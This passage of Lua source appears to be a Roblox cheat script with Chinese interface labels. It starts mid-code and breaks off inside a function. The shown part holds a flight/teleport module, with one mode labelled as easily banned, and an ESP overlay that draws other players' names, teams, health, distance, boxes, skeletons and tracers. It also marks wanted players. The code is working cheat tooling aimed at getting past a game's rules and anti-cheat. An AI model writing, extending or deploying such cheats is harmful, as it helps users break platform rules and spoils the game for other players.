        local distance   = remaining.Magnitude

        if distance > 0 then
            local steps   = math.ceil(distance / Flight.MaxStepSize)
            local stepVec = remaining / steps
            for i = 1, steps do
                if not Flight.Active or Flight.Mode ~= "传送" then break end
                currentPos = currentPos + stepVec
                local rot = getTeleportRotation(hrp, camera)
                hrp.CFrame = CFrame.new(currentPos) * rot
                hrp.Velocity = Vector3.zero
            end
        else
            local rot = getTeleportRotation(hrp, camera)
            hrp.CFrame = CFrame.new(targetPos) * rot
            hrp.Velocity = Vector3.zero
        end

        if hum then
            hum:ChangeState(Enum.HumanoidStateType.Climbing)
        end
    end

    local function updateFlightPhysics()
        if not Flight.Active then return end
        local hrp = getHRP()
        local camera = Workspace.CurrentCamera
        if hrp and camera then
            if Flight.BodyGyro then
                Flight.BodyGyro.CFrame = camera.CFrame
            end
            if Flight.BodyVelocity then
                Flight.BodyVelocity.Velocity = camera.CFrame.LookVector * Flight.Speed
            end
        end
    end

    local function updateFlight()
        if not Flight.Active then return end
        if Flight.Mode == "传送" then
            updateFlightTeleport()
        else
            updateFlightPhysics()
        end
    end

    local function cleanupFlight()
        Flight.Active = false
        if Flight.BodyVelocity then
            Flight.BodyVelocity:Destroy()
            Flight.BodyVelocity = nil
        end
        if Flight.BodyGyro then
            Flight.BodyGyro:Destroy()
            Flight.BodyGyro = nil
        end
        if flightConnection then
            flightConnection:Disconnect()
            flightConnection = nil
        end
        local _, hum = getHRP()
        if hum then
            pcall(function()
                hum:ChangeState(Enum.HumanoidStateType.Running)
            end)
        end
    end

    _G.FlightModule = {
        enable = function()
            local hrp = getHRP()
            if not hrp then return end

            cleanupFlight()
            Flight.Active = true
            Flight.lastTime = tick()

            if Flight.Mode == "物理" then
                Flight.BodyVelocity = Instance.new("BodyVelocity")
                Flight.BodyVelocity.MaxForce = Vector3.new(math.huge, math.huge, math.huge)
                Flight.BodyVelocity.Parent = hrp

                Flight.BodyGyro = Instance.new("BodyGyro")
                Flight.BodyGyro.MaxTorque = Vector3.new(math.huge, math.huge, math.huge)
                Flight.BodyGyro.Parent = hrp
            else
                local _, hum = getHRP()
                if hum then
                    hum:ChangeState(Enum.HumanoidStateType.Climbing)
                end
            end

            flightConnection = RunService.Heartbeat:Connect(updateFlight)
        end,

        disable = function()
            cleanupFlight()
        end,

        setSpeed = function(speed)
            Flight.Speed = math.clamp(speed or 30, 1, 1000)
        end,

        setMode = function(mode)

            if mode == "物理[易封禁]" then mode = "物理" end
            if mode ~= "传送" and mode ~= "物理" then return end
            local wasActive = Flight.Active
            if wasActive then
                cleanupFlight()
            end
            Flight.Mode = mode
            if wasActive then
                _G.FlightModule.enable()
            end
        end,

        setLockOrientation = function(lock)
            Flight.LockOrientation = lock and true or false
        end,

        getMode = function()
            return Flight.Mode
        end
    }
end)

run(function()
    local Services   = _G.FlightNoclipServices
    local RunService = Services.RunService
    local Flight     = _G.FlightNoclipConfig.Flight
    local flightToggle = nil
    local showQuickSwitch    = false
    local lockQuickSwitch    = false
    local savedQuickPosition = UDim2.new(0, 10, 0.5, -25)
    local quickGui           = nil
    local quickButton        = nil
    local rainbowConnection  = nil

    local function updateQuickButtonView()
        if not quickButton then return end
        if Flight.Active then
            quickButton.Text = "飞车: 开"
            quickButton.TextColor3 = Color3.fromRGB(0, 255, 0)
        else
            quickButton.Text = "飞车: 关"
            quickButton.TextColor3 = Color3.fromRGB(255, 0, 0)
        end
    end

    local function startRainbowAnimation()
        if rainbowConnection then
            rainbowConnection:Disconnect()
            rainbowConnection = nil
        end
        if not quickButton then return end
        local stroke = quickButton:FindFirstChild("RainbowStroke")
        if not stroke then return end
        rainbowConnection = RunService.RenderStepped:Connect(function()
            if not stroke or not stroke.Parent then
                if rainbowConnection then
                    rainbowConnection:Disconnect()
                    rainbowConnection = nil
                end
                return
            end
            local hue = tick() % 5 / 5
            stroke.Color = Color3.fromHSV(hue, 1, 1)
        end)
    end

    local function destroyQuickSwitch()
        if rainbowConnection then
            rainbowConnection:Disconnect()
            rainbowConnection = nil
        end
        if quickGui then
            quickGui:Destroy()
            quickGui = nil
            quickButton = nil
        end
    end

    local function createQuickSwitch()
        destroyQuickSwitch()
        if not showQuickSwitch then return end
        quickGui = Instance.new("ScreenGui")
        quickGui.Name = "FlightQuickSwitch"
        quickGui.ResetOnSpawn = false
        quickGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
        quickGui.Parent = game:GetService("CoreGui")
        quickButton = Instance.new("TextButton")
        quickButton.Name = "FlightButton"
        quickButton.Size = UDim2.new(0, 80, 0, 35)
        quickButton.Position = savedQuickPosition
        quickButton.BackgroundColor3 = Color3.fromRGB(20, 20, 20)
        quickButton.BackgroundTransparency = 0.4
        quickButton.BorderSizePixel = 0
        quickButton.Font = Enum.Font.GothamSemibold
        quickButton.TextSize = 12
        quickButton.TextWrapped = true
        quickButton.Parent = quickGui

        if lockQuickSwitch then
            quickButton.Active = false
            quickButton.Draggable = false
            quickButton.Selectable = false
        else
            quickButton.Active = true
            quickButton.Draggable = true
            quickButton.Selectable = true
        end

        local buttonCorner = Instance.new("UICorner")
        buttonCorner.CornerRadius = UDim.new(0, 8)
        buttonCorner.Parent = quickButton
        local buttonStroke = Instance.new("UIStroke")
        buttonStroke.Name = "RainbowStroke"
        buttonStroke.Thickness = 1.5
        buttonStroke.Color = Color3.fromRGB(255, 0, 0)
        buttonStroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
        buttonStroke.LineJoinMode = Enum.LineJoinMode.Round
        buttonStroke.Parent = quickButton
        updateQuickButtonView()
        startRainbowAnimation()

        quickButton.MouseButton1Click:Connect(function()
            local newState = not Flight.Active
            Flight.Active = newState
            if newState then
                _G.FlightModule.enable()
            else
                _G.FlightModule.disable()
            end
            updateQuickButtonView()
            if flightToggle and type(flightToggle.SetState) == "function" then
                flightToggle:SetState(newState)
            end
        end)

        quickButton:GetPropertyChangedSignal("Position"):Connect(function()
            if not lockQuickSwitch then
                savedQuickPosition = quickButton.Position
            end
        end)
    end

    local function updateQuickSwitchLock()
        if not quickButton then return end
        if lockQuickSwitch then
            quickButton.Active = false
            quickButton.Draggable = false
            quickButton.Selectable = false
            quickButton.Position = savedQuickPosition
        else
            quickButton.Active = true
            quickButton.Draggable = true
            quickButton.Selectable = true
        end
    end

    flightToggle = WindUI:Toggle({
        Title = "开始飞行",
        Value = false,
        Callback = function(state)
            Flight.Active = state
            if state then
                _G.FlightModule.enable()
            else
                _G.FlightModule.disable()
            end
            updateQuickButtonView()
        end
    })

    WindUI:Dropdown({
        Title = "飞行模式",
        Values = {"传送", "物理[易封禁]"},
        Value = "传送",
        Callback = function(v)
            _G.FlightModule.setMode(v)
        end
    })

    WindUI:Toggle({
        Title = "锁定飞行朝向",
        Value = false,
        Callback = function(state)
            _G.FlightModule.setLockOrientation(state)
        end
    })

    WindUI:Input({
        Title = "飞行速度",
        Value = "50",
        PlaceholderText = "50",
        Callback = function(input)
            local speed = tonumber(input)
            if speed then
                _G.FlightModule.setSpeed(speed)
            end
        end
    })
    WindUI:Toggle({
        Title = "显示飞行快捷键悬浮窗",
        Value = false,
        Callback = function(state)
            showQuickSwitch = state
            if state then
                createQuickSwitch()
            else
                destroyQuickSwitch()
            end
        end
    })
    WindUI:Toggle({
        Title = "固定悬浮窗位置",
        Value = false,
        Callback = function(state)
            lockQuickSwitch = state
            updateQuickSwitchLock()
        end
    })
end)

run(function()
    local LocalPlayer = _G.FlightNoclipServices.LocalPlayer
    local Flight      = _G.FlightNoclipConfig.Flight
    LocalPlayer.CharacterAdded:Connect(function()
        task.wait(1)
        if Flight.Active then
            _G.FlightModule.disable()
            Flight.Active = false
        end
    end)
end)

    local ET = DS:Tab({ Title = "ESP", Icon = "eye" })
local run = function(func) func() end

run(function()
    local playerESPEnabled = false
    local espData          = { trackers = {}, connections = {} }
    local selectedTeams    = {}
    local allTeamNames     = {"Chef", "Civilian", "Delivery", "Farmer", "Fire", "Police", "Medical", "Prisoner", "Road Service", "Transit"}
    local teamChineseNames = {
        Chef = "厨师", Civilian = "平民", Delivery = "配送员", Farmer = "农民", Fire = "消防员",
        Police = "警察", Medical = "医护人员", Prisoner = "囚犯", ["Road Service"] = "道路服务", Transit = "交通"
    }
    for _, teamName in ipairs(allTeamNames) do selectedTeams[teamName] = true end
    local teamColors = {
        Chef = Color3.fromRGB(255, 200, 0), Civilian = Color3.fromRGB(100, 200, 255), Delivery = Color3.fromRGB(255, 150, 50),
        Farmer = Color3.fromRGB(50, 200, 50), Fire = Color3.fromRGB(255, 50, 50), Police = Color3.fromRGB(50, 100, 255),
        Medical = Color3.fromRGB(255, 50, 255), Prisoner = Color3.fromRGB(255, 150, 150),
        ["Road Service"] = Color3.fromRGB(255, 255, 100), Transit = Color3.fromRGB(100, 255, 255)
    }
    local FUGITIVE_COLOR = Color3.fromRGB(255, 90, 60)

    local espElements = {
        name = false,
        distance = false,
        health = false,
        highlight = false,
        tracer = false,
        box = false,
        headDot = false,
        skeleton = false,
        hpBar = false,
        aliveCheck = false,
        wallCheck = false,
        friendCheck = false,
    }

    local tracerOrigin = "屏幕底部"
    local textPosition = "上方"
    local showFugitive = true

    local SKELETON_R15 = {
        {"Head", "UpperTorso"}, {"UpperTorso", "LowerTorso"}, {"UpperTorso", "LeftUpperArm"},
        {"LeftUpperArm", "LeftLowerArm"}, {"LeftLowerArm", "LeftHand"}, {"UpperTorso", "RightUpperArm"},
        {"RightUpperArm", "RightLowerArm"}, {"RightLowerArm", "RightHand"}, {"LowerTorso", "LeftUpperLeg"},
        {"LeftUpperLeg", "LeftLowerLeg"}, {"LeftLowerLeg", "LeftFoot"}, {"LowerTorso", "RightUpperLeg"},
        {"RightUpperLeg", "RightLowerLeg"}, {"RightLowerLeg", "RightFoot"}
    }
    local SKELETON_R6 = {
        {"Head", "Torso"}, {"Torso", "Left Arm"}, {"Torso", "Right Arm"}, {"Torso", "Left Leg"}, {"Torso", "Right Leg"}
    }
    local MAX_BONES = #SKELETON_R15

    local function getSkeletonBones(model)
        if model:FindFirstChild("UpperTorso") and model:FindFirstChild("LowerTorso") then return SKELETON_R15 end
        return SKELETON_R6
    end

    local function getPlrPos(p)
        if not p then return nil end
        local ch = p.Character
        if ch then
            local part = ch:FindFirstChild("HumanoidRootPart") or ch:FindFirstChild("UpperTorso") or ch:FindFirstChild("Torso") or ch:FindFirstChild("Head")
            if part and part.Position.Magnitude > 1 then return part.Position end
        end
        local ap = p:GetAttribute("CharacterPosition") or p:GetAttribute("DelayedCharacterPosition")
        if ap and typeof(ap) == "Vector3" then return ap end
        return nil
    end

    local function isFugitive(player)
        if not player then return false end
        local wantedLevel = player:GetAttribute("WantedLevel")
        if wantedLevel and wantedLevel > 0 then return true end
        if player:GetAttribute("Pursuit") then return true end
        return false
    end

    local function isFriend(player)
        if not espElements.friendCheck then return false end
        if player == game.Players.LocalPlayer then return false end
        local localPlayer = game.Players.LocalPlayer
        if player.IsFriendsWith then
            return player:IsFriendsWith(localPlayer.UserId)
        end
        return false
    end

    local function isVisibleThroughWall(targetPart)
        if not espElements.wallCheck then return true end
        local localPlayer = game.Players.LocalPlayer
        local myChar = localPlayer.Character
        if not myChar then return true end
        local myRoot = myChar:FindFirstChild("HumanoidRootPart") or myChar:FindFirstChild("Head")
        if not myRoot then return true end
        if not targetPart then return false end
        local origin = myRoot.Position
        local dir = targetPart.Position - origin
        local rayParams = RaycastParams.new()
        rayParams.FilterDescendantsInstances = {myChar, localPlayer}
        rayParams.FilterType = Enum.RaycastFilterType.Exclude
        rayParams.IgnoreWater = true
        local hit = workspace:Raycast(origin, dir, rayParams)
        if hit and hit.Instance then
            if hit.Instance:IsDescendantOf(targetPart.Parent) then return true end
            return false
        end
        return true
    end

    local ESP_VISIBILITY_PARTS = {
        "Head", "UpperTorso", "Torso", "LowerTorso",
        "LeftUpperArm", "RightUpperArm", "LeftUpperLeg", "RightUpperLeg"
    }

    local function hasAnyVisiblePart(character)
        if not espElements.wallCheck then return true end
        if not character then return false end
        for _, name in ipairs(ESP_VISIBILITY_PARTS) do
            local part = character:FindFirstChild(name)
            if part and isVisibleThroughWall(part) then return true end
        end
        return false
    end

    local function cleanESP()
        for _, tracker in pairs(espData.trackers) do
            if tracker.screenGui then tracker.screenGui:Destroy() end
            if tracker.highlight then tracker.highlight:Destroy() end
            if tracker.hpBarScreen then tracker.hpBarScreen:Destroy() end
            if tracker.box then tracker.box:Remove() end
            if tracker.headDot then tracker.headDot:Remove() end
            if tracker.skeletonLines then
                for _, line in ipairs(tracker.skeletonLines) do line:Remove() end
            end
            if tracker.characterConnection then tracker.characterConnection:Disconnect() end
            if tracker.update then tracker.update:Disconnect() end
            if tracker.ancestryConnection then tracker.ancestryConnection:Disconnect() end
            if tracker.teamConnection then tracker.teamConnection:Disconnect() end
            if tracker.combatConn1 then tracker.combatConn1:Disconnect() end
            if tracker.combatConn2 then tracker.combatConn2:Disconnect() end
            if tracker.combatConn3 then tracker.combatConn3:Disconnect() end
            if tracker.tracerLine then tracker.tracerLine:Remove() end
        end
        for _, conn in pairs(espData.connections) do
            if conn then conn:Disconnect() end
        end
        espData.trackers = {}
        espData.connections = {}
    end

    local function getRootPart(character)
        return character and (character:FindFirstChild("HumanoidRootPart") or character:FindFirstChildWhichIsA("BasePart"))
    end

    local function getPlayerTeam(player)
        local team = player.Team
        if team then return team.Name end
        return nil
    end

    local function getHealth(player)
        if not player or not player.Character then return nil end
        local humanoid = player.Character:FindFirstChild("Humanoid")
        if humanoid then return math.floor(humanoid.Health) end
        return nil
    end

    local function shouldShowESP(player)
        if not player or player == game.Players.LocalPlayer then return false end
        if not playerESPEnabled then return false end
        if not getPlrPos(player) and not (player.Character and player.Character.Parent) then return false end

        if espElements.aliveCheck then
            local humanoid = player.Character and player.Character:FindFirstChildOfClass("Humanoid")
            if not humanoid or humanoid.Health <= 0 then return false end
        end

        if espElements.wallCheck then
            if not hasAnyVisiblePart(player.Character) then return false end
        end

        if espElements.friendCheck and isFriend(player) then return false end

        if showFugitive and isFugitive(player) then return true end
        local teamName = getPlayerTeam(player)
        if not teamName or not selectedTeams[teamName] then return false end
        return true
    end

    local function updateESPDisplay(player)
        for _, tracker in pairs(espData.trackers) do
            if tracker.player == player then
                local teamName = getPlayerTeam(player)
                local isFug    = isFugitive(player)
                local teamColor
                local chineseName
                if showFugitive and isFug then
                    teamColor = FUGITIVE_COLOR
                    chineseName = "逃犯"
                else
                    teamColor = teamColors[teamName] or Color3.fromRGB(0, 255, 0)
                    chineseName = teamChineseNames[teamName] or teamName
                end
                if tracker.nameLabel then
                    tracker.nameLabel.Text = "[" .. chineseName .. "] " .. player.Name
                    tracker.nameLabel.TextColor3 = teamColor
                end
                if tracker.distLabel then tracker.distLabel.TextColor3 = teamColor end
                if tracker.highlight then
                    tracker.highlight.FillColor = teamColor
                    tracker.highlight.OutlineColor = teamColor
                end
                if tracker.tracerLine then tracker.tracerLine.Color = teamColor end
                if tracker.box then tracker.box.Color = teamColor end
                if tracker.headDot then tracker.headDot.Color = teamColor end
                if tracker.skeletonLines then
                    for _, line in ipairs(tracker.skeletonLines) do line.Color = teamColor end
                end
                break
            end
        end
    end

    local function createESP(player)
        if not shouldShowESP(player) then return end

        for i, tracker in pairs(espData.trackers) do
            if tracker.player == player then
                if tracker.screenGui then tracker.screenGui:Destroy() end
                if tracker.highlight then tracker.highlight:Destroy() end
                if tracker.hpBarScreen then tracker.hpBarScreen:Destroy() end
                if tracker.box then tracker.box:Remove() end
                if tracker.headDot then tracker.headDot:Remove() end
                if tracker.skeletonLines then
                    for _, line in ipairs(tracker.skeletonLines) do line:Remove() end
                end
                if tracker.characterConnection then tracker.characterConnection:Disconnect() end
                if tracker.update then tracker.update:Disconnect() end
                if tracker.ancestryConnection then tracker.ancestryConnection:Disconnect() end
                if tracker.teamConnection then tracker.teamConnection:Disconnect() end
                if tracker.combatConn1 then tracker.combatConn1:Disconnect() end
                if tracker.combatConn2 then tracker.combatConn2:Disconnect() end
                if tracker.combatConn3 then tracker.combatConn3:Disconnect() end
                if tracker.tracerLine then tracker.tracerLine:Remove() end
                table.remove(espData.trackers, i)
                break
            end
        end

        local model = nil
        if player.Character and player.Character.Parent then model = player.Character end
        local targetPos = getPlrPos(player)
        if not targetPos and not model then return end

        local teamName = getPlayerTeam(player)
        local isFug    = isFugitive(player)
        local teamColor
        local chineseName
        if showFugitive and isFug then
            teamColor = FUGITIVE_COLOR
            chineseName = "逃犯"
        else
            teamColor = teamColors[teamName] or Color3.fromRGB(0, 255, 0)
            chineseName = teamChineseNames[teamName] or teamName
        end

        local screenGui = Instance.new("ScreenGui")
        screenGui.Name = "PlayerESP_Text"
        screenGui.ResetOnSpawn = false
        screenGui.IgnoreGuiInset = true
        screenGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
        screenGui.Parent = game.CoreGui

        local textContainer = Instance.new("Frame")
        textContainer.Name = "TextContainer"
        textContainer.BackgroundTransparency = 1
        textContainer.Size = UDim2.new(0, 220, 0, 40)
        textContainer.Position = UDim2.new(0, -9999, 0, -9999)
        textContainer.Visible = false
        textContainer.Parent = screenGui

        local nameLabel = Instance.new("TextLabel")
        nameLabel.Name = "NameLabel"
        nameLabel.Size = UDim2.new(1, 0, 0.5, 0)
        nameLabel.Position = UDim2.new(0, 0, 0, 0)
        nameLabel.BackgroundTransparency = 1
        nameLabel.TextColor3 = teamColor
        nameLabel.TextSize = 14
        nameLabel.Font = Enum.Font.SourceSansBold
        nameLabel.Text = "[" .. chineseName .. "] " .. player.Name
        nameLabel.TextYAlignment = Enum.TextYAlignment.Bottom
        nameLabel.TextStrokeTransparency = 0.4
        nameLabel.TextStrokeColor3 = Color3.fromRGB(0, 0, 0)
        nameLabel.Visible = espElements.name
        nameLabel.Parent = textContainer

        local distLabel = Instance.new("TextLabel")
        distLabel.Name = "DistLabel"
        distLabel.Size = UDim2.new(1, 0, 0.5, 0)
        distLabel.Position = UDim2.new(0, 0, 0.5, 0)
        distLabel.BackgroundTransparency = 1
        distLabel.TextColor3 = teamColor
        distLabel.TextSize = 12
        distLabel.Font = Enum.Font.SourceSans
        distLabel.TextYAlignment = Enum.TextYAlignment.Top
        distLabel.TextStrokeTransparency = 0.4
        distLabel.TextStrokeColor3 = Color3.fromRGB(0, 0, 0)
        distLabel.Visible = (espElements.distance or espElements.health)
        distLabel.Parent = textContainer

        local highlight = Instance.new("Highlight")
        highlight.Name = "PlayerESP_Highlight"
        if model then
            highlight.Adornee = model
            highlight.Enabled = espElements.highlight
        else
            highlight.Enabled = false
        end
        highlight.FillColor = teamColor
        highlight.FillTransparency = 0.75
        highlight.OutlineColor = teamColor
        highlight.OutlineTransparency = 0
        highlight.Parent = game.CoreGui

        local tracerLine = Drawing.new("Line")
        tracerLine.Thickness = 1
        tracerLine.Color = teamColor
        tracerLine.Transparency = 0.5
        tracerLine.Visible = false

        local boxSquare = Drawing.new("Square")
        boxSquare.Thickness = 1
        boxSquare.Color = teamColor
        boxSquare.Filled = false
        boxSquare.Transparency = 1
        boxSquare.Visible = false

        local headDot = Drawing.new("Circle")
        headDot.Radius = 4
        headDot.Thickness = 2
        headDot.Color = teamColor
        headDot.Filled = true
        headDot.Transparency = 1
        headDot.Visible = false

        local hpBarScreen = Instance.new("ScreenGui")
        hpBarScreen.Name = "PlayerESP_HPBar"
        hpBarScreen.ResetOnSpawn = false
        hpBarScreen.IgnoreGuiInset = true
        hpBarScreen.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
        hpBarScreen.Parent = game.CoreGui

        local hpBarContainer = Instance.new("Frame")
        hpBarContainer.Name = "HPBarContainer"
        hpBarContainer.BackgroundColor3 = Color3.fromRGB(18, 18, 24)
        hpBarContainer.BorderSizePixel = 0
        hpBarContainer.Size = UDim2.new(0, 3, 0, 60)
        hpBarContainer.Visible = espElements.hpBar
        hpBarContainer.Parent = hpBarScreen

        local hpBarCorner = Instance.new("UICorner")
        hpBarCorner.CornerRadius = UDim.new(1, 0)
        hpBarCorner.Parent = hpBarContainer

        local hpBarStroke = Instance.new("UIStroke")
        hpBarStroke.Color = Color3.fromRGB(0, 0, 0)
        hpBarStroke.Thickness = 0.8
        hpBarStroke.Transparency = 0.2
        hpBarStroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
        hpBarStroke.Parent = hpBarContainer

        local hpBarClip = Instance.new("Frame")
        hpBarClip.Name = "HPBarClip"
        hpBarClip.BackgroundTransparency = 1
        hpBarClip.BorderSizePixel = 0
        hpBarClip.Size = UDim2.new(1, 0, 1, 0)
        hpBarClip.ClipsDescendants = true
        hpBarClip.ZIndex = 1
        hpBarClip.Parent = hpBarContainer

        local hpBarClipCorner = Instance.new("UICorner")
        hpBarClipCorner.CornerRadius = UDim.new(1, 0)
        hpBarClipCorner.Parent = hpBarClip

        local hpBarFill = Instance.new("Frame")
        hpBarFill.Name = "HPBarFill"
        hpBarFill.BackgroundColor3 = Color3.fromRGB(80, 255, 120)
        hpBarFill.BorderSizePixel = 0
        hpBarFill.Size = UDim2.new(1, 0, 1, 0)
        hpBarFill.ZIndex = 2
        hpBarFill.Parent = hpBarClip

        local hpBarFillCorner = Instance.new("UICorner")
        hpBarFillCorner.CornerRadius = UDim.new(1, 0)
        hpBarFillCorner.Parent = hpBarFill

        local skeletonLines = {}
        for i = 1, MAX_BONES do
            local line = Drawing.new("Line")
            line.Thickness = 1.5
            line.Color = teamColor
            line.Transparency = 1
            line.Visible = false
            table.insert(skeletonLines, line)
        end

        local updateConnection

        local function hideAll()
            if tracerLine then tracerLine.Visible = false end
            if boxSquare then boxSquare.Visible = false end
            if headDot then headDot.Visible = false end
            if skeletonLines then
                for _, line in ipairs(skeletonLines) do line.Visible = false end
            end
            if textContainer then textContainer.Visible = false end
            if hpBarContainer then hpBarContainer.Visible = false end
        end

        local function updateDisplay()
            if not shouldShowESP(player) then
                hideAll()
                return
            end

            local curModel = player.Character

            if espElements.aliveCheck then
                local humanoid = curModel and curModel:FindFirstChildOfClass("Humanoid")
                if not humanoid or humanoid.Health <= 0 then
                    hideAll()
                    return
                end
            end

            if espElements.wallCheck then
                if not hasAnyVisiblePart(curModel) then
                    hideAll()
                    return
                end
            end

            local currentTeamName = getPlayerTeam(player)
            local currentIsFug    = isFugitive(player)
            local currentColor
            local currentName
            if showFugitive and currentIsFug then
                currentColor = FUGITIVE_COLOR
                currentName = "逃犯"
            else
                currentColor = teamColors[currentTeamName] or Color3.fromRGB(0, 255, 0)
                currentName = teamChineseNames[currentTeamName] or currentTeamName
            end

            local cam = workspace.CurrentCamera
            if not cam then hideAll(); return end

            local localPlayer = game.Players.LocalPlayer
            local myChr = localPlayer.Character
            local myRoot = getRootPart(myChr)
            local targetPos = getPlrPos(player)

            if nameLabel then
                nameLabel.Text = "[" .. currentName .. "] " .. player.Name
                nameLabel.TextColor3 = currentColor
                nameLabel.Visible = espElements.name
            end

            if espElements.distance or espElements.health then
                local displayText = ""
                local dist = nil
                if myRoot and targetPos then
                    dist = (myRoot.Position - targetPos).Magnitude
                end
                if espElements.distance and espElements.health then
                    local health    = getHealth(player)
                    local healthStr = health and tostring(health) or "?"
                    displayText = string.format("[%.1f/%s]", dist or 0, healthStr)
                elseif espElements.distance then
                    displayText = dist and string.format("[%.1f]", dist) or "[-]"
                elseif espElements.health then
                    local health    = getHealth(player)
                    local healthStr = health and tostring(health) or "?"
                    displayText = "[" .. healthStr .. "]"
                end
                if distLabel then
                    distLabel.Text = displayText
                    distLabel.TextColor3 = currentColor
                    distLabel.Visible = (espElements.distance or espElements.health)
                end
            end

            if not targetPos then hideAll(); return end

            local boxPosX, boxPosY, boxW, boxH = nil, nil, nil, nil
            local head = curModel and curModel:FindFirstChild("Head")
            local hrp  = curModel and curModel:FindFirstChild("HumanoidRootPart")
            if head and hrp then
                local headPos, headOn = cam:WorldToViewportPoint(head.Position + Vector3.new(0, 0.5, 0))
                local footPos, footOn = cam:WorldToViewportPoint(hrp.Position - Vector3.new(0, 3, 0))
                if headOn and footOn then
                    local top    = headPos.Y
                    local bottom = footPos.Y
                    local height = math.abs(bottom - top)
                    local width  = height * 0.6
                    local centerX = headPos.X
                    boxPosX = centerX - width / 2
                    boxPosY = top
                    boxW    = width
                    boxH    = height
                end
            else
                local topPos, topOn = cam:WorldToViewportPoint(targetPos + Vector3.new(0, 3, 0))
                local botPos, botOn = cam:WorldToViewportPoint(targetPos - Vector3.new(0, 3, 0))
                if topOn and botOn then
                    local top = topPos.Y
                    local bottom = botPos.Y
                    local height = math.abs(bottom - top)
                    local width  = height * 0.6
                    local centerX = topPos.X
                    boxPosX = centerX - width / 2
                    boxPosY = top
                    boxW    = width
                    boxH    = height
                end
            end

            local screenPos, onScreen = cam:WorldToViewportPoint(targetPos)
            if not onScreen or not boxPosX then hideAll(); return end

            if textContainer then
                textContainer.Visible = true
                local textWidth  = 220
                local textHeight = 38
                local textX = boxPosX + boxW / 2 - textWidth / 2
                local textY
                if textPosition == "上方" then
                    textY = boxPosY - textHeight
                else
                    textY = boxPosY + boxH / 2 - textHeight / 2
                end
                textContainer.Position = UDim2.new(0, textX, 0, textY)
                textContainer.Size = UDim2.new(0, textWidth, 0, textHeight)
            end

            if espElements.tracer and tracerLine then
                tracerLine.Visible = true
                local vp = cam.ViewportSize
                if tracerOrigin == "屏幕中心" then
                    tracerLine.From = Vector2.new(vp.X / 2, vp.Y / 2)
                elseif tracerOrigin == "屏幕顶部" then
                    tracerLine.From = Vector2.new(vp.X / 2, 0)
                elseif tracerOrigin == "头部" then
                    local hd = curModel and curModel:FindFirstChild("Head")
                    if hd then
                        local hp, hon = cam:WorldToViewportPoint(hd.Position)
                        tracerLine.From = hon and Vector2.new(hp.X, hp.Y) or Vector2.new(vp.X / 2, vp.Y)
                    else
                        tracerLine.From = Vector2.new(vp.X / 2, vp.Y)
                    end
                else
                    tracerLine.From = Vector2.new(vp.X / 2, vp.Y)
                end
                tracerLine.To = Vector2.new(screenPos.X, screenPos.Y)
            elseif tracerLine then
                tracerLine.Visible = false
            end

            if espElements.box and boxSquare then
                boxSquare.Size     = Vector2.new(boxW, boxH)
                boxSquare.Position = Vector2.new(boxPosX, boxPosY)
                boxSquare.Color    = currentColor
                boxSquare.Visible  = true
            elseif boxSquare then
                boxSquare.Visible = false
            end

            if hpBarContainer and hpBarFill and espElements.hpBar then
                local humanoid = curModel and curModel:FindFirstChildOfClass("Humanoid")
                if humanoid and humanoid.MaxHealth > 0 then
                    local ratio = math.clamp(humanoid.Health / humanoid.MaxHealth, 0, 1)
                    hpBarFill.Size = UDim2.new(1, 0, ratio, 0)
                    hpBarFill.Position = UDim2.new(0, 0, 1 - ratio, 0)
                    local hpColor
                    if ratio > 0.5 then
                        local t = (1 - ratio) * 2
                        hpColor = Color3.fromRGB(math.floor(80 + (255 - 80) * t), math.floor(255 - (255 - 200) * t), math.floor(120 - 120 * t))
                    else
                        local t = (0.5 - ratio) * 2
                        hpColor = Color3.fromRGB(255, math.floor(200 - (200 - 60) * t), math.floor(80 - 80 * t))
                    end
                    hpBarFill.BackgroundColor3 = hpColor
                    local barWidth = 3
                    local barGap   = 2
                    local barX     = boxPosX - barGap - barWidth
                    local barY     = boxPosY
                    hpBarContainer.Size     = UDim2.new(0, barWidth, 0, boxH)
                    hpBarContainer.Position = UDim2.new(0, barX, 0, barY)
                    hpBarContainer.Visible  = true
                else
                    hpBarContainer.Visible = false
                end
            elseif hpBarContainer then
                hpBarContainer.Visible = false
            end

            if espElements.headDot and headDot then
                local hd = curModel and curModel:FindFirstChild("Head")
                local hpos, on
                if hd then hpos, on = cam:WorldToViewportPoint(hd.Position + Vector3.new(0, 1, 0))
                else hpos, on = cam:WorldToViewportPoint(targetPos + Vector3.new(0, 3.5, 0)) end
                if on then
                    headDot.Position = Vector2.new(hpos.X, hpos.Y)
                    headDot.Color    = currentColor
                    headDot.Visible  = true
                else
                    headDot.Visible = false
                end
            elseif headDot then
                headDot.Visible = false
            end

            if espElements.skeleton and skeletonLines and curModel then
                local bones = getSkeletonBones(curModel)
                for i = 1, MAX_BONES do
                    local line = skeletonLines[i]
                    local bone = bones[i]
                    if bone then
                        local partA = curModel:FindFirstChild(bone[1])
                        local partB = curModel:FindFirstChild(bone[2])
                        if partA and partB then
                            local posA, onA = cam:WorldToViewportPoint(partA.Position)
                            local posB, onB = cam:WorldToViewportPoint(partB.Position)
                            if onA and onB then
                                line.From    = Vector2.new(posA.X, posA.Y)
                                line.To      = Vector2.new(posB.X, posB.Y)
                                line.Color   = currentColor
                                line.Visible = true
                            else line.Visible = false end
                        else line.Visible = false end
                    else line.Visible = false end
                end
            elseif skeletonLines then
                for _, line in ipairs(skeletonLines) do line.Visible = false end
            end

            if highlight then
                if curModel and highlight.Adornee ~= curModel then highlight.Adornee = curModel end
                highlight.Enabled = espElements.highlight and curModel ~= nil
                highlight.FillColor = currentColor
                highlight.OutlineColor = currentColor
            end
        end

        local combatConn1 = player:GetAttributeChangedSignal("CombatMode"):Connect(function() updateESPDisplay(player) end)
        local combatConn2 = player:GetAttributeChangedSignal("Pursuit"):Connect(function() updateESPDisplay(player) end)
        local combatConn3 = player:GetAttributeChangedSignal("WantedLevel"):Connect(function() updateESPDisplay(player) end)

        local function destroyTracker()
            if screenGui then screenGui:Destroy() end
            if highlight then highlight:Destroy() end
            if hpBarScreen then hpBarScreen:Destroy() end
            if boxSquare then boxSquare:Remove() end
            if headDot then headDot:Remove() end
            if skeletonLines then for _, line in ipairs(skeletonLines) do line:Remove() end end
            if combatConn1 then combatConn1:Disconnect() end
            if combatConn2 then combatConn2:Disconnect() end
            if combatConn3 then combatConn3:Disconnect() end
            if tracerLine then tracerLine:Remove() end
        end

